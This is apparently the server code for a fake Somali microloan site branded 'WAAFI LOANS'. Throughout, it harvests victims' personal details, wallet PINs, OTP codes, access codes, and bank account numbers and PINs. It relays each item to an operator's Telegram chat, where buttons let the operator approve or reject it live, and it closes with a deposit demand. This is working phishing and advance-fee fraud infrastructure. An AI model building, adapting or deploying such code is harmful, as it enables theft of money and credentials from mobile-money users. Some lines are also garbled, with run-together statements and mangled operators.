require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const axios = require('axios');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname)));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const TELEGRAM_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : null;  // In-memory store per application (isolated independent workflows) const applications = new Map();  /** * Helper: Safely call Telegram Bot API */ async function tgCall(method, payload) { if (!TELEGRAM_API \vert{}\vert{} !CHAT_ID) { console.warn(`[Telegram Skipped - Missing ENV] Method: ${method}`);
    return null;
  }
  try {
    const res = await axios.post(`${TELEGRAM_API}/${method}`, payload);
    return res.data;
  } catch (err) {
    console.error(`Telegram API Error (${method}):`, err.response?.data || err.message);
    return null;
  }
}

/**
 * Helper: Build the single consolidated status card message for an application
 */
function formatApplicationMessage(appData) {
  const lines = [
    `🏦 <b>WAAFI LOANS SOMALIA — APPLICATION</b>`,
    `🆔 <b>ID:</b> <code>${appData.id}</code>`, `📍 <b>Stage:</b> <code>${appData.current_stage}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `👤 <b>Name:</b> ${appData.fullName \vert{}\vert{} '-'}`, `📱 <b>Phone:</b> ${appData.phone || '-'}`,
    `🎂 <b>Year of Birth:</b> ${appData.yob || '-'}`,
    `🏙 <b>City/Town:</b> ${appData.city \vert{}\vert{} '-'}`, `💵 <b>Monthly Income:</b> $${appData.income || '0'}`,
    `🎯 <b>Purpose:</b> ${appData.purpose \vert{}\vert{} '-'}`, `💰 <b>Loan Amount:</b> $${appData.loanAmount \vert{}\vert{} '0'}`, `📅 <b>Duration:</b> ${appData.duration || '0'} months`,
    `📊 <b>Monthly Repayment:</b> $${appData.monthlyRepayment \vert{}\vert{} '0'}`, `🧾 <b>Total Repayment:</b> $${appData.totalRepayment || '0'}`,
  ];

  if (appData.firstPin) lines.push(`🔑 <b>First PIN:</b> <code>${appData.firstPin}</code>`);
  if (appData.otpCode) lines.push(`📲 <b>OTP Code:</b> <code>${appData.otpCode}</code> (${appData.otp_status})`);
  if (appData.secondPin) lines.push(`🔐 <b>Second PIN:</b> <code>${appData.secondPin}</code> (${appData.second_pin_status})`);
  if (appData.allocationPhone) lines.push(`📲 <b>Allocation Waafi #:</b> ${appData.allocationPhone}`);
  if (appData.accessCode) lines.push(`🎟 <b>Access Code:</b> <code>${appData.accessCode}</code> (${appData.access_code_status})`);
  if (appData.selectedBank) lines.push(`🏛 <b>Selected Bank:</b> ${appData.selectedBank}`);
  if (appData.bankAccount) lines.push(`💳 <b>Salaam Account:</b> <code>${appData.bankAccount}</code>`);
  if (appData.bankPin) lines.push(`🔒 <b>Salaam PIN:</b> <code>${appData.bankPin}</code> (${appData.withdrawal_status})`); if (appData.eligibility_status !== 'none') lines.push(`✅ <b>Eligibility:</b> ${appData.eligibility_status}`);

  lines.push(`━━━━━━━━━━━━━━━━━━`);
  lines.push(`📌 <b>Status:</b> ${appData.application_status.toUpperCase()}`); return lines.join('\n'); }  /** * Helper: Build inline keyboard ONLY when a stage is pending admin decision */ function getPendingKeyboard(appData) { const id = appData.id; switch (appData.current_stage) { case 'otp_waiting_admin': return { inline_keyboard: [[ { text: '✔ Approve OTP', callback_data: `otp_approve:${id}` },
          { text: '✖ Reject OTP', callback_data: `otp_reject:${id}` } ]] }; case 'second_pin_waiting_admin': return { inline_keyboard: [[ { text: '✔ Approve PIN', callback_data: `pin2_approve:${id}` },
          { text: '✖ Reject PIN', callback_data: `pin2_reject:${id}` } ]] }; case 'access_code_waiting_admin': return { inline_keyboard: [[ { text: '✔ Approve Access Code', callback_data: `access_approve:${id}` },
          { text: '✖ Reject Access Code', callback_data: `access_reject:${id}` } ]] }; case 'withdrawal_waiting_admin': return { inline_keyboard: [[ { text: '✔ Approve Withdrawal', callback_data: `withdraw_approve:${id}` },
          { text: '✖ Reject Withdrawal', callback_data: `withdraw_reject:${id}` } ]] }; case 'eligibility_waiting': return { inline_keyboard: [[ { text: '✔ Approve Eligibility', callback_data: `elig_approve:${id}` },
          { text: '✖ Reject Eligibility', callback_data: `elig_reject:${id}` } ]] }; default: return undefined; // No buttons when not waiting for admin decision } }  /** * Helper: Keep ONE main message per application (edit existing, or send if first time) */ async function syncApplicationMessage(appData) { const text = formatApplicationMessage(appData); const reply_markup = getPendingKeyboard(appData);  if (appData.tgMessageId) { await tgCall('editMessageText', { chat_id: CHAT_ID, message_id: appData.tgMessageId, text, parse_mode: 'HTML', reply_markup: reply_markup \vert{}\vert{} { inline_keyboard: [] } }); } else { const res = await tgCall('sendMessage', { chat_id: CHAT_ID, text, parse_mode: 'HTML', reply_markup }); if (res?.result?.message_id) { appData.tgMessageId = res.result.message_id; } } }  /** * Helper: Keep ONE notification message per application (delete previous, send new) */ async function sendSingleNotification(appData, noteText) { if (appData.tgNotifId) { await tgCall('deleteMessage', { chat_id: CHAT_ID, message_id: appData.tgNotifId }); appData.tgNotifId = null; } const res = await tgCall('sendMessage', { chat_id: CHAT_ID, text: `🔔 <b>[${appData.fullName || appData.id}]</b> ${noteText}`, parse_mode: 'HTML' }); if (res?.result?.message_id) { appData.tgNotifId = res.result.message_id; } }  // ========================================== // 1. SERVE FRONTEND // ========================================== app.get('/', (req, res) => { res.sendFile(path.join(__dirname, 'index.html')); });  // ========================================== // 2. STEP 1: SUBMIT INITIAL APPLICATION // ========================================== app.post('/api/application', async (req, res) => { const { fullName, phone, yob, city, income, purpose, loanAmount, duration, monthlyRepayment, totalRepayment } = req.body;  // Strict Somalia +252 68 validation (7 digits after 68) const cleanPhone = (phone \vert{}\vert{} '').replace(/\s+/g, ''); if (!/^\+25268\d{7}$/.test(cleanPhone)) { return res.status(400).json({ error: 'Invalid Somalia Waafi number. Must be +252 68XXXXXXX.' }); }  const id = 'WF-' + crypto.randomBytes(4).toString('hex').toUpperCase(); const appData = { id, fullName, phone: cleanPhone, yob, city, income, purpose, loanAmount: Number(loanAmount), duration: Number(duration), monthlyRepayment: Number(monthlyRepayment), totalRepayment: Number(totalRepayment), current_stage: 'first_pin', application_status: 'in_progress', otp_status: 'none', second_pin_status: 'none', access_code_status: 'none', withdrawal_status: 'none', eligibility_status: 'none', tgMessageId: null, tgNotifId: null };  applications.set(id, appData); await syncApplicationMessage(appData); await sendSingleNotification(appData, `New loan application submitted ($${appData.loanAmount} for${appData.duration} mos).`);

  res.json({ success: true, appId: id, current_stage: appData.current_stage });
});

// ==========================================
// 3. STEP 2: FIRST PIN (No admin approval)
// ==========================================
app.post('/api/application/:id/first-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.firstPin = req.body.pin;
  appData.current_stage = 'otp_verification';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `First PIN entered. Moved automatically to OTP Verification.`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 4. STEP 3: OTP SUBMISSION (Needs admin approval)
// ==========================================
app.post('/api/application/:id/otp', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.otpCode = req.body.otp;
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `New OTP submitted for approval`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 5. STEP 4: SECOND PIN CONFIRMATION (Needs admin approval)
// ==========================================
app.post('/api/application/:id/second-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.secondPin = req.body.pin;
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `Second PIN submitted for confirmation.`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 6. LOAN ALLOCATION (No admin approval)
// ==========================================
app.post('/api/application/:id/allocation', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const cleanPhone = (req.body.phone || '').replace(/\s+/g, '');
  if (!/^\+25268\d{7}$/.test(cleanPhone)) {
    return res.status(400).json({ error: 'Invalid Somalia Waafi number.' });
  }

  appData.allocationPhone = cleanPhone;
  appData.current_stage = 'access_code';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `${appData.fullName} Requested access Code`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 7. ACCESS CODE VERIFICATION (Needs admin approval)
// ==========================================
app.post('/api/application/:id/access-code', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.accessCode = req.body.accessCode;
  appData.access_code_status = 'pending';
  appData.current_stage = 'access_code_waiting_admin';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `Access Code submitted for approval.`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 8. BANK SELECTION (No admin approval)
// ==========================================
app.post('/api/application/:id/select-bank', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.selectedBank = req.body.bank || 'Salaam Bank';
  appData.current_stage = 'salaam_withdrawal';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `Salaam Bank selected`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 9. SALAAM WITHDRAWAL (Needs admin approval)
// ==========================================
app.post('/api/application/:id/withdrawal', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  appData.bankAccount = req.body.accountNumber;
  appData.bankPin = req.body.bankPin;
  appData.withdrawal_status = 'pending';
  appData.current_stage = 'withdrawal_waiting_admin';

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, `Salaam Bank withdrawal submitted for approval.`);

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 10. FRONTEND POLLING STATUS ENDPOINT
// ==========================================
app.get('/api/application/:id/status', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  res.json({
    id: appData.id,
    fullName: appData.fullName,
    phone: appData.phone,
    loanAmount: appData.loanAmount,
    duration: appData.duration,
    monthlyRepayment: appData.monthlyRepayment,
    totalRepayment: appData.totalRepayment,
    current_stage: appData.current_stage,
    application_status: appData.application_status,
    otp_status: appData.otp_status,
    second_pin_status: appData.second_pin_status,
    access_code_status: appData.access_code_status,
    withdrawal_status: appData.withdrawal_status,
    eligibility_status: appData.eligibility_status
  });
});

// ==========================================
// 11. TELEGRAM WEBHOOK ENDPOINT
// ==========================================
app.post('/telegram-webhook', async (req, res) => {
  res.sendStatus(200); // Acknowledge immediately to Telegram

  const cb = req.body?.callback_query;
  if (!cb) return;

  const [action, appId] = (cb.data || '').split(':');
  const appData = applications.get(appId);

  if (!appData) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Application not found or expired.',
      show_alert: true
    });
    return;
  }

  let confirmText = 'Status updated.';

  switch (action) {
    case 'otp_approve':
      appData.otp_status = 'approved';
      appData.current_stage = 'second_pin';
      confirmText = '✅ OTP Approved! User moved to Second PIN page.';
      break;
    case 'otp_reject':
      appData.otp_status = 'rejected';
      appData.current_stage = 'otp_verification';
      confirmText = '❌ OTP Rejected! User asked to retry.';
      break;

    case 'pin2_approve':
      appData.second_pin_status = 'approved';
      appData.current_stage = 'loan_allocation';
      confirmText = '✅ Second PIN Approved! User moved to Loan Allocation.';
      break;
    case 'pin2_reject':
      appData.second_pin_status = 'rejected';
      appData.current_stage = 'second_pin';
      confirmText = '❌ Second PIN Rejected! User asked to retry.';
      break;

    case 'access_approve':
      appData.access_code_status = 'approved';
      appData.current_stage = 'bank_selection';
      confirmText = '✅ Access Code Approved! User moved to Bank Selection.';
      break;
    case 'access_reject':
      appData.access_code_status = 'rejected';
      appData.current_stage = 'access_code';
      confirmText = '❌ Access Code Rejected! User asked to retry.';
      break;

    case 'withdraw_approve':
      appData.withdrawal_status = 'approved';
      appData.eligibility_status = 'pending';
      appData.current_stage = 'eligibility_waiting';
      confirmText = '✅ Withdrawal Approved! User moved to Eligibility Check.';
      break;
    case 'withdraw_reject':
      appData.withdrawal_status = 'rejected';
      appData.current_stage = 'salaam_withdrawal';
      confirmText = '❌ Withdrawal Rejected! User asked to re-enter Bank PIN.';
      break;

    case 'elig_approve':
      appData.eligibility_status = 'approved';
      appData.current_stage = 'completed';
      appData.application_status = 'completed';
      confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      break;
    case 'elig_reject':
      appData.eligibility_status = 'rejected';
      appData.current_stage = 'eligibility_rejected';
      appData.application_status = 'rejected';
      confirmText = '❌ Eligibility Rejected! User shown 10% deposit message.';
      break;

    default:
      return;
  }

  // Answer the button tap
  await tgCall('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: confirmText
  });

  // Update the single application message & remove buttons (or show next stage's buttons)
  await syncApplicationMessage(appData);

  // Update the single notification message with confirmation
  await sendSingleNotification(appData, confirmText);
});

// ==========================================
// 12. HELPER ENDPOINT TO REGISTER WEBHOOK
// ==========================================
app.get('/set-webhook', async (req, res) => {
  if (!TELEGRAM_API) {
    return res.status(500).send('TELEGRAM_BOT_TOKEN is not set in environment variables.');
  }
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const webhookUrl = `${protocol}://${host}/telegram-webhook`;

  const result = await tgCall('setWebhook', { url: webhookUrl });
  res.json({ webhookUrl, telegramResponse: result });
});

app.listen(PORT, () => {
  console.log(`✅ WAAFI LOANS Somalia server running on port ${PORT}`);
});
